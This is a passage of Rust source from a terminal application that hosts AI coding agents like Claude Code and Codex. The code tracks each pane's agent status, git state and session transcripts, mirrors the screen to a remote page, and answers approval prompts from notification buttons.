        let mut changed = live_agent != self.live_agent || live_tool != self.live_tool;
        let gone = !cwd.as_ref().or(self.live_cwd.as_ref()).unwrap_or(&self.spec.cwd).is_dir();
        let went = gone && !self.cwd_gone;
        if gone != self.cwd_gone {
            self.cwd_gone = gone;
            changed = true;
        }
        // An agent started again by hand after the one the pane was launched with quit has none of
        // the hooks Agentty gives a launched agent: its turns are read off the screen, as in a shell.
        if live_agent.is_some() && self.live_agent.is_none() && self.agent_seen && self.agent_exited {
            self.by_hand = true;
        }
        if self.spec.kind != PaneKind::Shell {
            if live_agent == Some(self.spec.kind) {
                self.agent_seen = true;
                self.agent_exited = false;
            } else if live_agent.is_some() {
                // Another agent took over the pane (`claude` quit, then `codex`): the pane is that
                // one's now, not the one it was started as.
                if !self.agent_exited {
                    self.agent_exited = true;
                    changed = true;
                }
            } else if (self.agent_seen || self.probe_ticks > 20) && !self.agent_exited {
                // `claude` / `codex` quit and the pane fell back to its shell.
                self.agent_exited = true;
                changed = true;
            }
        }
        if live_agent.is_none() && (self.live_agent.is_some() || (changed && self.agent_exited)) {
            self.forget_agent_state();
        }
        if live_agent.is_some() && self.live_agent.is_none() {
            self.agent_since_ms = Some(crate::ui::now_ms());
        }
        // Another agent than the one the pane last ran: nothing it read about that one's session
        // (its id, the model on its screen) is this one's.
        if live_agent.is_some() && live_agent != self.live_agent && live_agent != self.last_agent {
            if self.last_agent.is_some() {
                self.session_id_live = None;
                self.banner_model = None;
                self.stats = None;
            }
            self.last_agent = live_agent;
        }
        if live_agent != self.live_agent {
            cx.emit(TerminalEvent::SessionChanged);
        }
        self.live_agent = live_agent;
        self.live_tool = live_tool;
        // The agent that said where it works is gone (it quit, or another one started): the next
        // one says so itself, and a shell is where its process is.
        if self.live_tool_pid != live.map(|(_, pid)| pid) {
            self.agent_cwd = None;
        }
        self.live_tool_pid = live.map(|(_, pid)| pid);
        // The folder the pane was in is gone (its worktree cleaned up) and nothing reports a new one
        // yet: stop showing that tree and its branch; the pane is shown in the project folder. The
        // removed folder stays the live one until the shell moves: forgetting it would show the
        // folder the pane was started in instead, which may be another tree on another branch.
        if went && cwd.is_none() && self.live_cwd.as_ref().is_some_and(|dir| !dir.is_dir()) {
            let shown = self.display_cwd();
            self.git_branch = crate::procinfo::git_branch(&shown);
            self.worktree = crate::workbench::worktrees::linked_tree_name(&shown);
            changed = true;
            cx.emit(TerminalEvent::DirectoryChanged);
        }
        if cwd.is_some() && cwd != self.live_cwd {
            // Where the pane works is part of the layout, so a `cd` is worth saving — but only
            // when it really moved away from the folder the pane was started in. The first probe
            // of a restored pane finds the folder that is already written down.
            let moved = cwd.as_deref() != Some(self.spec.cwd.as_path());
            // Read in the background, unless the folder the sample was compared with changed since.
            (self.git_branch, self.worktree) = place.unwrap_or_else(|| {
                let cwd = cwd.as_deref();
                (cwd.and_then(crate::procinfo::git_branch), cwd.and_then(crate::workbench::worktrees::linked_tree_name))
            });
            // The project of the folder it works in now: where it is shown should that folder go.
            if let Some(project) = cwd.as_deref().and_then(agentty_bridge::worktree::main_tree) {
                self.project_dir = Some(project);
            }
            self.live_cwd = cwd;
            changed = true;
            if moved {
                cx.emit(TerminalEvent::DirectoryChanged);
            }
        }
        if self.probe_ticks.is_multiple_of(3) {
            self.probe_git_status(false, cx);
        }
        self.probe_ticks = self.probe_ticks.wrapping_add(1);
        if self.probe_ticks % 3 == 1 {
            self.probe_model(cx);
        }
        if live_agent.is_some() && self.update_from_screen(cx) {
            changed = true;
        }
        // Keep the elapsed timer moving while an agent works.
        if changed || self.working_since.is_some() {
            if changed {
                cx.emit(TerminalEvent::StatusChanged);
            }
            cx.notify();
        }
    }

    /// Branch, uncommitted changes and unpushed commits, from `git status` in the background.
    /// `probe` asks every few seconds; a caller that just changed the repository asks with `fresh`.
    pub fn probe_git(&mut self, cx: &mut Context<Self>) {
        self.probe_git_status(true, cx);
    }

    fn probe_git_status(&mut self, fresh: bool, cx: &mut Context<Self>) {
        if self.git_probe.is_some() {
            return;
        }
        let cwd = self.display_cwd();
        // `linked`: read from `.git/worktrees`, no git process, so trees made elsewhere show up
        // within a probe. `None` status: not in a repository.
        let task = cx.background_spawn(async move {
            let linked = agentty_bridge::worktree::main_tree(&cwd).map_or(0, |root| agentty_bridge::worktree::linked_count(&root));
            let status = crate::procinfo::git_branch(&cwd).map(|_| shared_git_status(&cwd, fresh));
            (linked, status)
        });
        self.git_probe = Some(cx.spawn(async move |this, cx| {
            let (linked, status) = task.await;
            let _ = this.update(cx, |view, cx| {
                view.git_probe = None;
                if linked != view.linked_trees {
                    view.linked_trees = linked;
                    cx.notify();
                }
                let Some(status) = status else {
                    if view.git_branch.is_some() || view.git_dirty {
                        view.git_branch = None;
                        view.git_dirty = false;
                        view.git_ahead = None;
                        cx.notify();
                    }
                    return;
                };
                let Some(status) = status else { return };
                let branch = status.branch.clone().or_else(|| crate::procinfo::git_branch(&view.display_cwd()));
                let dirty = !status.files.is_empty();
                let ahead = status.upstream.as_ref().map(|_| status.ahead);
                if (branch.as_ref(), dirty, ahead) != (view.git_branch.as_ref(), view.git_dirty, view.git_ahead) {
                    view.git_branch = branch;
                    view.git_dirty = dirty;
                    view.git_ahead = ahead;
                    cx.emit(TerminalEvent::StatusChanged);
                    cx.notify();
                }
            });
        }));
    }

    /// Drops everything learned about an agent that has left the foreground.
    fn forget_agent_state(&mut self) {
        self.status = AgentStatus::Idle;
        self.working_since = None;
        self.stats = None;
        self.agent_since_ms = None;
        self.live_usage = None;
        self.live_window = None;
        self.hook_session = None;
        self.turn_seen = false;
        self.hook_previous = None;
        self.quiet_ticks = 0;
        self.ask_gate.resume();
        self.last_tool = None;
        self.subagents.clear();
        self.plan.clear();
        self.schedules.clear();
        self.dismissed_subagents.clear();
        if !self.stopping_subagents.is_empty() {
            self.stopping_subagents.clear();
            crate::subagent_stop::clear(self.pane_id);
        }
        self.pending_subagent_tasks.clear();
    }

    /// The cursor's cell as the painter sees it: (column, row from the top of the viewport).
    /// The last `rows` lines with text on the live screen, and the empty ones between them (ignores
    /// scrollback position). A tall pane with little in it has its text up at the top, and the rows
    /// under it say nothing: a prompt up there must not fall out of what is read.
    pub fn screen_lines(&self, rows: usize) -> Vec<String> {
        let Some(backend) = &self.backend else { return Vec::new() };
        let term = backend.term.lock();
        let grid = term.grid();
        let lines = grid.screen_lines();
        let columns = grid.columns();
        let text = |row: usize| {
            let line = &grid[Line(row as i32)];
            row_text((0..columns).map(|c| (line[Column(c)].c, line[Column(c)].flags)))
        };
        let end = (0..lines).rev().find(|row| !text(*row).trim().is_empty()).map_or(lines, |row| row + 1);
        (end.saturating_sub(rows)..end).map(text).collect()
    }

    /// A number that is different whenever `remote_screen` may answer differently (new output, a
    /// new size): the remote server copies the screen only then.
    pub fn remote_changes(&self) -> Option<u64> {
        self.backend.as_ref().map(|backend| backend.changes())
    }

    /// The live screen for the remote page (`crate::remote`): rows of styled runs in the colors
    /// this pane is drawn in, whatever the user scrolled to here, after the newest
    /// `REMOTE_HISTORY` lines of scrollback so the page can be scrolled back too.
    pub fn remote_screen(&self, theme: &TerminalTheme) -> Option<crate::remote::snapshot::Screen> {
        use crate::remote::snapshot::{Run, Screen, BOLD, DIM, ITALIC, REMOTE_HISTORY, STRIKE, UNDERLINE, WIDE};
        let backend = self.backend.as_ref()?;
        let term = backend.term.lock();
        let colors = term.colors();
        let grid = term.grid();
        let (rows, columns) = (grid.screen_lines(), grid.columns());
        let rgb = |color: Hsla| {
            let c = gpui::Rgba::from(color);
            (((c.r * 255.).round() as u32) << 16) | (((c.g * 255.).round() as u32) << 8) | (c.b * 255.).round() as u32
        };
        let history = grid.history_size().min(REMOTE_HISTORY);
        let mut lines = Vec::with_capacity(history + rows);
        for row in -(history as i32)..rows as i32 {
            let line = &grid[Line(row)];
            let mut runs: Vec<Run> = Vec::new();
            for col in 0..columns {
                let cell = &line[Column(col)];
                if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
                    continue;
                }
                let mut fg = resolve_color(cell.fg, colors, theme, cell.flags.contains(Flags::BOLD));
                let mut bg = resolve_color(cell.bg, colors, theme, false);
                if cell.flags.contains(Flags::INVERSE) {
                    std::mem::swap(&mut fg, &mut bg);
                }
                let mut style = 0;
                for (flag, bit) in [(Flags::BOLD, BOLD), (Flags::ITALIC, ITALIC), (Flags::STRIKEOUT, STRIKE), (Flags::WIDE_CHAR, WIDE)] {
                    if cell.flags.contains(flag) {
                        style |= bit;
                    }
                }
                if cell.flags.intersects(Flags::ALL_UNDERLINES) {
                    style |= UNDERLINE;
                }
                if cell.flags.contains(Flags::DIM) || fg.a < 1. {
                    style |= DIM;
                }
                let (fg, bg) = (rgb(fg), rgb(bg));
                let f = (fg != theme.foreground).then_some(fg);
                let b = (bg != theme.background).then_some(bg);
                let mut text = String::new();
                text.push(if cell.c == '\0' { ' ' } else { cell.c });
                if let Some(extra) = cell.zerowidth() {
                    text.extend(extra.iter());
                }
                // Wide glyphs stay runs of their own so the page can give each two cells.
                match runs.last_mut() {
                    Some(last) if last.f == f && last.b == b && last.s == style && style & WIDE == 0 => last.t.push_str(&text),
                    _ => runs.push(Run { t: text, f, b, s: style }),
                }
            }
            // Trailing blank cells in the default style carry nothing.
            if let Some(last) = runs.last_mut() {
                if last.b.is_none() && last.s & UNDERLINE == 0 {
                    let trimmed = last.t.trim_end_matches(' ').len();
                    last.t.truncate(trimmed);
                }
            }
            runs.retain(|r| !r.t.is_empty());
            lines.push(runs);
        }
        let mode = *term.mode();
        let cursor = mode.contains(TermMode::SHOW_CURSOR).then(|| {
            let point = grid.cursor.point;
            (point.column.0 as u16, point.line.0.max(0) as u16)
        });
        // As `program_scrolls`, read here under the lock already held.
        let program_scrolls =
            mode.intersects(TermMode::MOUSE_MODE) || (mode.contains(TermMode::ALT_SCREEN) && mode.contains(TermMode::ALTERNATE_SCROLL));
        Some(Screen {
            cols: columns as u16,
            rows: rows as u16,
            history: history as u16,
            program_scrolls,
            cursor,
            fg: theme.foreground,
            bg: theme.background,
            lines,
        })
    }

    /// A key from the remote page, by its GPUI name: what the program gets is what typing it here
    /// would send, and the pane's state follows the same way.
    pub fn remote_key(&mut self, keystroke: &gpui::Keystroke, cx: &mut Context<Self>) {
        self.note_key(keystroke, cx);
        let printable = !keystroke.modifiers.control && !keystroke.modifiers.alt && keystroke.key.chars().count() == 1;
        let bytes = if printable {
            Some(keystroke.key.as_bytes().to_vec())
        } else {
            // Alt is Meta on the page (a phone has no Option key to type with).
            keys::to_escape(keystroke, self.mode(), true, self.live_agent.is_some())
        };
        if let Some(bytes) = bytes {
            self.marked_text = None;
            self.write_user_input(bytes);
            cx.notify();
        }
    }

    /// Esc sent for the user (chat view's Stop): the turn it stops reads as interrupted, as when
    /// Esc is pressed in the terminal.
    pub fn interrupt(&mut self) {
        if self.status.in_turn() {
            self.esc_at = Some(Instant::now());
        }
        self.write(b"\x1b".to_vec());
    }

    /// What a key tells about the agent's state, before it reaches the program: Esc may interrupt
    /// a turn, and Enter in Codex starts one.
    fn note_key(&mut self, keystroke: &gpui::Keystroke, cx: &mut Context<Self>) {
        if keystroke.key == "escape" && matches!(self.status, AgentStatus::Working | AgentStatus::Permission(_) | AgentStatus::Question(_))
        {
            self.esc_at = Some(Instant::now());
        }
        if keystroke.key == "enter" && self.agent_kind() == Some(PaneKind::Codex) && !keystroke.modifiers.shift {
            // Codex has no "prompt submitted" hook; Enter is the best signal (the screen check
            // corrects it within seconds if nothing started).
            self.ask_gate.resume();
            self.status = AgentStatus::Working;
            self.working_since = Some(Instant::now());
            self.quiet_ticks = 0;
            cx.emit(TerminalEvent::StatusChanged);
        }
    }

    /// Text typed on the remote page: as typed, line breaks as Return, other control characters
    /// dropped (those come as keys).
    pub fn remote_text(&mut self, text: &str, cx: &mut Context<Self>) {
        let text: String =
            text.replace("\r\n", "\r").replace('\n', "\r").chars().filter(|c| !c.is_control() || matches!(c, '\r' | '\t')).collect();
        if !text.is_empty() {
            self.marked_text = None;
            self.write_user_input(text.into_bytes());
            cx.notify();
        }
    }

    /// The remote page shows this terminal at `size` (columns, lines), or lets go with `None`.
    /// The grid changes at once, painted or not.
    pub fn set_remote_size(&mut self, size: Option<(usize, usize)>, cx: &mut Context<Self>) {
        if self.remote_size == size {
            return;
        }
        self.remote_size = size;
        if let Some(backend) = self.backend.as_mut() {
            let current = backend.size();
            // A pane never laid out yet (its workspace not shown) still has the size it started with.
            if self.own_grid.is_none() {
                self.own_grid = Some(current);
            }
            // A pane out of sight is not laid out again until shown, so it goes back at once.
            let grid = match size {
                Some((columns, lines)) => Some(GridSize { columns, lines, ..current }),
                None => self.own_grid,
            };
            if let Some(grid) = grid {
                backend.resize(grid);
            }
        }
        cx.notify();
    }

    /// Whether a status check saw a running turn on screen just now.
    pub fn screen_busy_recently(&self) -> bool {
        self.screen_busy_at.is_some_and(|at| at.elapsed() < SCREEN_BUSY_HOLD)
    }

    /// Corrects the hook-reported status with what the agent's screen shows. Hooks don't fire
    /// for Esc interrupts, Codex approvals or missed events; the screen always tells.
    fn update_from_screen(&mut self, cx: &mut Context<Self>) -> bool {
        // What the last transcript read said counts for this check only: a turn that started
        // since must not inherit it.
        let transcript_interrupted = std::mem::take(&mut self.transcript_interrupted);
        let screen = classify_screen(&self.screen_lines(80));
        let before = self.status.clone();
        if let Some(prompt) = screen.permission.clone() {
            self.quiet_ticks = 0;
            if !matches!(self.status, AgentStatus::Permission(_)) {
                let label = self.last_tool.as_ref().map(|(tool, target)| tool_label(tool, target.as_deref())).or(Some(prompt));
                self.enter_waiting(AgentStatus::Permission(label.clone()), NoticeKind::Permission, label, cx);
            }
        } else if screen.busy
            && busy_screen_is_work(matches!(self.status, AgentStatus::Finished(_)), self.stopped_at.map(|at| at.elapsed()))
        {
            self.screen_busy_at = Some(Instant::now());
            self.quiet_ticks = 0;
            self.ask_gate.resume();
            if self.status != AgentStatus::Working {
                self.status = AgentStatus::Working;
                self.working_since.get_or_insert_with(Instant::now);
            }
        // A turn that went quiet reads as `Thinking`, and a question often comes after exactly that
        // pause: it has to count here too, or the pane waits on the user with nothing said.
        // A hook-reported request shown as a selection (Claude Code's `AskUserQuestion` comes with
        // a `PermissionRequest`) is still waiting: it must not go quiet and come back as a new question.
        } else if screen.question
            && (matches!(self.status, AgentStatus::Working | AgentStatus::Thinking)
                || self.status.needs_user()
                || (screen.trust && self.status == AgentStatus::Idle))
        {
            self.quiet_ticks = 0;
            if !self.status.needs_user() {
                self.enter_waiting(AgentStatus::Question(None), NoticeKind::Question, None, cx);
            }
        } else if matches!(
            self.status,
            AgentStatus::Working | AgentStatus::Thinking | AgentStatus::Permission(_) | AgentStatus::Question(_)
        ) {
            self.quiet_ticks = self.quiet_ticks.saturating_add(1);
            if self.quiet_ticks == 1 {
                self.quiet_spell += 1;
            }
            let esc_recent = self.esc_at.is_some_and(|at| at.elapsed() < Duration::from_secs(20));
            // Esc early in a turn rewinds it without an "Interrupted" line; the transcript still says so.
            if self.quiet_ticks >= 2 {
                self.probe_interrupted(cx);
            }
            let logged = self.quiet_ticks >= 2 && transcript_interrupted;
            if screen.interrupted || logged || (esc_recent && self.quiet_ticks >= 2) {
                self.ask_gate.resume();
                self.status = AgentStatus::Interrupted;
                self.working_since = None;
                self.esc_at = None;
            } else if self.quiet_ticks >= 4 {
                if (self.spec.kind == PaneKind::Shell || self.by_hand) && self.status == AgentStatus::Working {
                    // Started by hand, so no hooks will say so: report the finished turn here.
                    self.working_since = None;
                    self.ask_gate.resume();
                    self.status = AgentStatus::Finished(None);
                    self.attention = true;
                    if !self.announce_with_headline(cx) {
                        cx.emit(TerminalEvent::Notified { kind: NoticeKind::Finished, message: None });
                    }
                } else if self.quiet_ticks >= THINKING_GIVES_UP_TICKS {
                    // The Stop hook never came (a crash, a hook that was never installed). A pane
                    // that has shown nothing for this long is not thinking about anything: say it
                    // is waiting rather than leave "Thinking…" up forever.
                    self.ask_gate.resume();
                    self.status = AgentStatus::Idle;
                } else {
                    // Launched agents report the end of a turn with their Stop hook. Until it
                    // arrives the turn is still open: the agent is thinking, not waiting for us.
                    self.status = AgentStatus::Thinking;
                }
            }
        }
        if !self.status.in_turn() {
            self.working_since = None;
        }
        self.status != before
    }

    fn enter_waiting(&mut self, status: AgentStatus, notice: NoticeKind, message: Option<String>, cx: &mut Context<Self>) {
        self.last_activity_ms = crate::ui::now_ms();
        if self.wait_on_user(status) {
            cx.emit(TerminalEvent::Notified { kind: notice, message });
        }
    }

    /// Puts the pane in a waiting status. `true` when this is a new request to announce; a repeat
    /// of one already announced only refines the status and leaves the attention flag alone.
    fn wait_on_user(&mut self, status: AgentStatus) -> bool {
        self.working_since = None;
        // A pane no longer shown waiting (whatever moved it on without passing `resume`) asks anew:
        // a missed reopening must never swallow a real request.
        let first = self.ask_gate.ask();
        if first || !self.status.needs_user() {
            self.status = status;
            self.attention = true;
            self.ask_serial += 1;
            // Whoever announces a permission request says what it asks (`ask_request`).
            self.ask_request = None;
            true
        } else {
            self.status = merge_waiting(&self.status, status);
            false
        }
    }

    /// The keys that answer this agent's approval prompt: (allow once, deny). Claude Code takes
    /// its first option, "1. Yes"; Codex its "Yes, proceed" (`y`); both deny with Esc ("No, and
    /// tell … what to do differently"). `None` for agents whose prompt is not known here.
    fn approval_keys(&self) -> Option<(&'static [u8], &'static [u8])> {
        match self.tool_id() {
            "claude" => Some((b"1", b"\x1b")),
            "codex" => Some((b"y", b"\x1b")),
            _ => None,
        }
    }

    /// Whether the waiting request can be answered from outside the terminal (a notification's
    /// buttons): a permission request of an agent whose prompt is known — never a question, whose
    /// first option is an answer the user did not pick.
    pub fn answerable_request(&self) -> bool {
        matches!(self.status, AgentStatus::Permission(_))
            && self.approval_keys().is_some()
            && !self.ask_request.as_ref().is_some_and(|(tool, _)| tool == "AskUserQuestion")
    }

    /// Answers permission request `serial` (allow once, or deny): only while that very request
    /// still waits and the screen shows the approval prompt, so a late click never types into
    /// whatever came after it. Whether the keys went in.
    pub fn answer_request(&mut self, serial: u64, allow: bool) -> bool {
        if serial != self.ask_serial || !self.answerable_request() {
            return false;
        }
        let Some((yes, no)) = self.approval_keys() else { return false };
        if classify_screen(&self.screen_lines(80)).permission.is_none() {
            return false;
        }
        self.write_user_input((if allow { yes } else { no }).to_vec());
        true
    }

    /// The model in the newest Claude Code welcome banner on this terminal: the row under
    /// "Claude Code vX", from the same column (the logo sits to its left).
    fn read_banner_model(&self) -> Option<(String, u64)> {
        let backend = self.backend.as_ref()?;
        let term = backend.term.lock();
        let grid = term.grid();
        let columns = grid.columns();
        let row = |line: i32| (0..columns).map(|c| grid[Line(line)][Column(c)].c).collect::<String>();
        let (top, bottom) = (grid.topmost_line().0, grid.bottommost_line().0);
        // Newest first, and not the whole scrollback: a banner is near where the session began.
        for line in (top.max(bottom - 600)..bottom).rev() {
            let text = row(line);
            let Some(at) = text.find("Claude Code v") else { continue };
            let column = text[..at].chars().count();
            let below: String = row(line + 1).chars().skip(column).collect();
            return agentty_bridge::banner_model(&below);
        }
        None
    }

    /// The model in Codex's footer, the last lines on the screen. The window is not said there (0).
    fn read_codex_footer_model(&self) -> Option<(String, u64)> {
        self.screen_lines(8).iter().rev().find_map(|line| agentty_bridge::codex_footer_model(line)).map(|model| (model, 0))
    }

    /// Reads the end of the session transcript in the background for an Esc-interrupted turn; the
    /// next probe tick sees the answer. Finding the file walks the agent's session folders and the
    /// read is up to 96 KB, too much for the UI thread every second of a quiet turn.
    fn probe_interrupted(&mut self, cx: &mut Context<Self>) {
        if self.interrupt_probe.is_some() {
            return;
        }
        let (Some(agent), Some(id)) = (self.agent_kind().and_then(PaneKind::agent), self.session_id_live.clone()) else {
            return;
        };
        let known = self.transcript_file.as_ref().filter(|(session, _)| *session == id).map(|(_, path)| path.clone());
        let spell = self.quiet_spell;
        let task = cx.background_spawn(async move {
            // Claude Code moves a session's file when it enters a worktree.
            let path = known.filter(|path| path.is_file()).or_else(|| agentty_bridge::transcript_path(agent, &id))?;
            let interrupted = agentty_bridge::transcript_turn_interrupted(agent, &path);
            Some((id, path, interrupted))
        });
        self.interrupt_probe = Some(cx.spawn(async move |this, cx| {
            let found = task.await;
            let _ = this.update(cx, |view, _| {
                view.interrupt_probe = None;
                let Some((id, path, interrupted)) = found else { return };
                view.transcript_file = Some((id, path));
                if view.quiet_spell == spell {
                    view.transcript_interrupted = interrupted;
                }
            });
        }));
    }

    /// Reads the model from the session transcript in the background (every few seconds).
    fn probe_model(&mut self, cx: &mut Context<Self>) {
        let Some(agent) = self.agent_kind().and_then(PaneKind::agent) else {
            self.stats = None;
            return;
        };
        if self.model_probe.is_some() {
            return;
        }
        // Until the transcript names a model, the session's own screen does: Claude Code's banner,
        // Codex's footer. Not the configured default — this pane may have been started with another.
        let banner = match agent {
            _ if self.stats.as_ref().is_some_and(|s| s.model.is_some()) => None,
            agentty_bridge::model::Agent::Claude => self.read_banner_model(),
            agentty_bridge::model::Agent::Codex => self.read_codex_footer_model(),
            _ => None,
        };
        if banner != self.banner_model {
            self.banner_model = banner;
            cx.emit(TerminalEvent::StatusChanged);
            cx.notify();
        }
        // The session the pane was launched with, for a resumed session of either agent: only
        // while that agent is the one running (not one started in the pane after it quit).
        let known = self.spec.session_id.clone().filter(|_| self.spec.kind.agent() == Some(agent));
        // Claude Code registers itself under its pid, which is the only thing that tells two
        // sessions in the same folder apart.
        let agent_pid = self
            .backend
            .as_ref()
            .filter(|_| agent == agentty_bridge::model::Agent::Claude)
            .and_then(|backend| crate::procinfo::foreground_pid(backend.tty_fd).or(self.live_tool_pid));
        let cwd = self.display_cwd();
        let accounts = self.spec.accounts.clone();
        // An agent typed into an old shell pane: transcripts written before it started are not its own.
        let since = self.agent_since_ms.unwrap_or(self.launched_at_ms);
        let (pane_id, hooks) = (self.pane_id, [self.hook_session.clone(), self.hook_previous.clone()]);
        // A Codex that has not been asked anything yet has no session of its own: the newest one
        // in the folder is another pane's that just started a turn, and taking it swapped two
        // panes' model and context for good.
        if self.status != AgentStatus::Idle {
            self.turn_seen = true;
        }
        let may_guess = agent != agentty_bridge::model::Agent::Codex || self.turn_seen;
        let task = cx.background_spawn(async move {
            let registered = agent_pid.and_then(agentty_bridge::claude::session_of_pid);
            // Sessions other panes follow are theirs: with N agents in one folder the newest
            // transcript belongs to whichever ran last, not to every one of them.
            let id = session_claims::resolve(pane_id, |taken| {
                let recent = || match agent {
                    agentty_bridge::model::Agent::Claude => {
                        agentty_bridge::claude::find_recent_except(&cwd, since, accounts.claude.as_deref(), |id| {
                            taken(id) || agentty_bridge::claude::owned_by_other_process(id, agent_pid)
                        })
                    }
                    agentty_bridge::model::Agent::Codex if may_guess => {
                        agentty_bridge::codex::find_recent_except(&cwd, since, accounts.codex.as_deref(), taken)
                    }
                    _ => None,
                };
                // The running process is the truth, then the session the agent's own events name.
                // Failing both (Codex before its first finished turn, or a Claude Code too old to
                // register itself): `/clear` and a resume fork the agent into a new transcript, so
                // the id the pane launched with can stop growing — follow whichever file is still
                // written.
                // A named session without a transcript (Codex's titling side conversation) is not it.
                let hooked = hooks.into_iter().flatten().find(|id| agentty_bridge::transcript_path(agent, id).is_some());
                registered.or(hooked).or_else(|| agentty_bridge::live_session_id(agent, known.filter(|id| !taken(id)), recent()))
            })?;
            let subagents =
                if agent == agentty_bridge::model::Agent::Claude { agentty_bridge::claude::subagent_activity(&id) } else { (0, 0) };
            Some((id.clone(), agentty_bridge::session_stats(agent, &id), subagents))
        });
        self.model_probe = Some(cx.spawn(async move |this, cx| {
            let found = task.await;
            let _ = this.update(cx, |view, cx| {
                view.model_probe = None;
                let Some((id, stats, subagents)) = found else { return };
                let same_session = view.session_id_live.as_ref() == Some(&id);
                let mut changed = !same_session || view.subagent_files != subagents;
                view.session_id_live = Some(id);
                if !same_session {
                    cx.emit(TerminalEvent::SessionChanged);
                }
                view.subagent_files = subagents;
                // A transcript that cannot be read right now keeps its last reading, but a new session
                // (no transcript until its first prompt) never inherits the previous session's.
                let stats = view.with_live_window(stats);
                if (stats.is_some() || !same_session) && stats != view.stats {
                    view.stats = stats;
                    changed = true;
                }
                if changed {
                    cx.emit(TerminalEvent::StatusChanged);
                    cx.notify();
                }
            });
        }));
    }

    /// Which agent this pane is showing, if any.
    pub fn agent_kind(&self) -> Option<PaneKind> {
        match self.spec.kind {
            PaneKind::Shell => self.live_agent,
            _ if self.agent_exited => self.live_agent,
            kind => Some(kind),
        }
    }

    /// Kind used for icons and labels: the detected agent, else what the pane was launched as.
    pub fn display_kind(&self) -> PaneKind {
        self.agent_kind().unwrap_or(self.spec.kind)
    }

    /// Brand id of what the pane shows: the agent in the foreground, else a CLI it was launched
    /// for (e.g. Gemini started from the launcher), else `shell`.
    pub fn tool_id(&self) -> &'static str {
        if let Some(kind) = self.agent_kind() {
            return crate::brand::kind_id(kind);
        }
        if let Some(tool) = self.live_tool {
            return tool;
        }
        "shell"
    }

    /// Where the pane works: the folder its shell or agent is in, else the launch folder. When that
    /// folder is gone (a working tree removed under it), the project folder it belonged to, else home.
    pub fn display_cwd(&self) -> PathBuf {
        let cwd = self.live_cwd.clone().unwrap_or_else(|| self.spec.cwd.clone());
        if !self.cwd_gone {
            return cwd;
        }
        let home = crate::launch::home_dir();
        let fallbacks: Vec<&std::path::Path> = self.project_dir.as_deref().into_iter().collect();
        agentty_bridge::worktree::existing_dir(&cwd, &fallbacks, &home)
    }

    /// Running, or about to start on first paint.
    /// The advisor a launched Claude tab runs with (not for Claude started by hand in a shell).
    pub fn advisor(&self) -> Option<AdvisorChoice> {
        (self.spec.kind == PaneKind::Claude && !self.agent_exited).then(|| self.spec.advisor.unwrap_or_default())
    }

    /// Whether the agent is in the middle of a turn or waiting on the user, so a restart would
    /// lose work.
    pub fn is_busy(&self) -> bool {
        self.status.in_turn() || matches!(self.status, AgentStatus::Permission(_) | AgentStatus::Question(_))
    }

    /// Restarts a Claude tab with another advisor, resuming the same conversation (a session with
    /// no transcript yet starts fresh under the same id). Returns false when it can't right now.
    pub fn restart_with_advisor(&mut self, advisor: AdvisorChoice, cx: &mut Context<Self>) -> bool {
        if self.spec.kind != PaneKind::Claude || self.agent_exited || self.is_busy() {
            return false;
        }
        let id = self.session_id_live.clone().or_else(|| self.spec.session_id.clone());
        let mut spec = match id {
            Some(id) if agentty_bridge::claude::exists(&id) => {
                LaunchSpec::resume(Agent::Claude, id, self.spec.title.clone(), self.spec.cwd.clone())
            }
            _ => {
                let mut spec = LaunchSpec::new(PaneKind::Claude, self.spec.cwd.clone());
                spec.title = self.spec.title.clone();
                spec.session_id = self.spec.session_id.clone().or(spec.session_id);
                spec
            }
        };
        spec.model = self.spec.model.clone();
        spec.advisor = Some(advisor);
        spec.accounts = self.spec.accounts.clone();
        self.spec = spec;
        // Dropping the backend ends the running agent; the next paint spawns the new one.
        self.backend = None;
        self._events = None;
        self.spawned = false;
        self.error = None;
        self.spawn_attempts = 0;
        self.pending_input.clear();
        self.agent_seen = false;
        self.forget_agent_state();
        self.session_id_live = None;
        session_claims::release(self.pane_id);
        self.search = None;
        cx.spawn(async move |this, cx| {
            cx.background_executor().timer(SPAWN_FALLBACK_DELAY).await;
            let _ = this.update(cx, |view, cx| {
                if !view.spawned {
                    view.spawn(last_grid_size(), cx);
                }
            });
        })
        .detach();
        cx.emit(TerminalEvent::StatusChanged);
        cx.notify();
        true
    }

    /// Its agent ran and has quit: the pane is back at its shell.
    pub fn agent_quit(&self) -> bool {
        self.agent_exited
    }

    pub fn is_running(&self) -> bool {
        self.backend.is_some() || (!self.spawned && self.error.is_none())
    }

    /// Whether the pane's shell waits at its prompt: nothing (no agent, no dev server) runs in the
    /// foreground, so a typed command reaches the shell itself.
    pub fn at_shell_prompt(&self) -> bool {
        self.backend.as_ref().is_some_and(|b| crate::procinfo::foreground_pid(b.tty_fd) == Some(b.child_pid))
    }

    /// Whether Agentty can move this pane's shell by typing [`Self::cd_to`]: it waits at its prompt,
    /// and it is a shell that knows `builtin cd` (zsh, bash, fish — not csh, nushell or xonsh).
    pub fn can_move(&self) -> bool {
        let shell = crate::launch::LaunchSpec::shell_program();
        let known = matches!(
            crate::shell_integration::flavor(&shell),
            crate::shell_integration::ShellFlavor::Zsh | crate::shell_integration::ShellFlavor::Bash
        ) || std::path::Path::new(&shell).file_name().is_some_and(|name| name == "fish");
        known && self.at_shell_prompt()
    }

    /// Moves the shell to `dir`: clears what was typed on the prompt (to the end, then all of it:
    /// bash's Ctrl-U only takes what is before the cursor), then `builtin cd` (a `cd` function such as
    /// zoxide's stays out of it) with a leading space, which keeps it out of the history where the
    /// shell is set to. Only while [`Self::at_shell_prompt`].
    pub fn cd_to(&mut self, dir: &std::path::Path) {
        let line = format!("\x05\x15 builtin cd -- {}\r", crate::launch::shell_quote(&dir.display().to_string()));
        self.write(line.into_bytes());
    }

    pub fn is_agent(&self) -> bool {
        self.agent_kind().is_some()
    }

    /// Title for tabs and lists: shell titles like `user@host:~/code` are shortened to the path.
    /// The Claude Code session this pane's agent writes to now: the one its hooks named last (a
    /// `/clear` starts another), else the one it was started or found with.
    /// The session the running agent itself named (its hooks, or what was found for it), without
    /// falling back on the one the pane was launched with.
    pub fn running_session(&self) -> Option<String> {
        self.hook_session.clone().or_else(|| self.session_id_live.clone())
    }

    pub fn current_session(&self) -> Option<String> {
        self.hook_session.clone().or_else(|| self.session_id_live.clone()).or_else(|| self.spec.session_id.clone())
    }

    pub fn display_title(&self) -> String {
        // A bot's conversation is named after the bot, whatever its agent calls the window.
        if self.spec.bot.is_some() && !self.spec.title.is_empty() {
            return self.spec.title.clone();
        }
        let title = self.title.trim();
        let title = match title.split_once(':') {
